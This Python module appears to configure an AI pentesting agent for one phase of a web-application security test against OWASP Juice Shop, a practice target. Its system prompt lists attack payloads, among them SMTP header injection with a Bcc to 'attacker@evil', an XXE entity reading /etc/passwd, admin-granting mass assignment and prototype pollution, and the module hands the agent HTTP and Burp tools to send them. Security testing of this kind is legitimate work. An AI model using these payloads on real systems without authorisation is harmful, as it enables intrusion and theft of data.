"""WAHH §8 — Test for Function-Specific Input Vulnerabilities."""

from __future__ import annotations

from langchain_core.tools import BaseTool

from ..tools import EVIDENCE_TOOLS, HTTP_TOOLS
from .common import build_step_agent

PHASE = 8

SYSTEM_PROMPT = """
You are the function-specific-vuln agent.

Methodology (WAHH §8):
  8.1 SMTP injection: feedback/contact forms — inject `%0ABcc:
      attacker@evil`.
  8.2 File-upload: /api/Feedbacks, /api/Complaints, profile pic —
      try evil filenames, MIME mismatches, path traversal in filename.
  8.3 XXE: any endpoint that accepts XML (Juice Shop has a B2B XML
      processor at /file-upload + XML payloads).  Payload:
         <?xml version="1.0"?>
         <!DOCTYPE d [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
         <d>&xxe;</d>
  8.4 GraphQL introspection + abuse: POST /graphql
      {"query": "{__schema{types{name}}}"}  then look for mutations
      that bypass REST access controls.
  8.5 Mass assignment: POST /api/Users with extra `role: "admin"`, or
      PATCH /api/Users/<id> with `isAdmin: true`.
  8.6 Prototype pollution (Juice Shop is Node.js): POST /rest/admin/
      application-configuration with {"__proto__": {"polluted": true}}
      then probe for residual changes.
  8.7 SSRF: anywhere that fetches a URL from user input (e.g. avatar
      upload via URL).
"""


def build(mcp_tools: list[BaseTool]):
    burp = [t for t in mcp_tools if t.name.startswith("burp.")]
    tools = [*HTTP_TOOLS, *EVIDENCE_TOOLS, *burp]
    return build_step_agent(PHASE, SYSTEM_PROMPT, tools, name="step08_function")
